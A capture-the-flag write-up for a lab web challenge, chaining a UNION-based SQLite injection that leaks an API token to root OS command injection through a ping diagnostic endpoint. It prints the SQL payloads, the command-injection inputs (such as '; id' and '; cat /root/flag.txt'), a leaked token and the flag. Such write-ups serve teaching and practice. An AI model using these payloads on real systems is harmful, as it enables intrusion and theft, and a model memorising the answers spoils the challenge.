# Chimera Telemetry Exfil — Operation Chimera, Telemetry portal SQLi + RCE

## Category
Web

## Summary
Cortex Dynamics' node telemetry portal takes a `q` search parameter and
concatenates it straight into a SQL query against a SQLite database — a
classic UNION-based SQL injection, confirmed by SQLite's own error text
("unrecognized token", "same number of result columns"). Dumping
`sqlite_master` reveals a `secrets(id, name, token)` table sitting next to
the expected `nodes` table; selecting from it leaks an `ops_api` token.
That token unlocks `/diag`, a ping-style network diagnostic tool that
passes its `host` parameter straight to a shell `ping` call with no
sanitization — OS command injection, running as root. From there, reading
`/root/flag.txt` is direct.

## Steps
1. `GET /search?q=` returns all nodes; `GET /search?q='` triggers a SQLite
   syntax error (`unrecognized token: "'"`), confirming unsanitized string
   concatenation into the query.
2. Bisect the UNION column count: `q=x' UNION SELECT NULL,NULL,NULL--`
   succeeds (no "same number of result columns" error) at **3 columns**.
3. Dump the schema:
   `q=x' UNION SELECT 1,name,sql FROM sqlite_master WHERE type='table'--`
   → reveals `nodes(id, name, status)` and `secrets(id, name, token)`.
4. Leak the token: `q=x' UNION SELECT id,name,token FROM secrets--`
   → `ops_api` / `opskey_a7fd894fc7aef2d0f97f13a9`.
5. `GET /diag` with no token says "Valid ops_api token required."; passing
   `?token=<leaked>` (as a query param — header variants like
   `Authorization: Bearer` and `X-Ops-Token` are *not* accepted) authorizes
   and runs `ping 127.0.0.1` by default, echoing its output.
6. The `host` parameter is concatenated into the shell `ping` command with
   no sanitization: `host=127.0.0.1; id` appends `id`'s output
   (`uid=0(root) gid=0(root) groups=0(root)`) after the ping result —
   confirmed root command injection.
7. `host=127.0.0.1; cat /root/flag.txt` via the same injection reads the
   flag directly from the diagnostic output.

## Reproduce
```bash
python3 "vLAB/Web/Chimera Telemetry Exfil/solve.py" 172.17.2.23
```

## Flag
`vLAB{web-extreme-exfil_8563a4f88a96}`
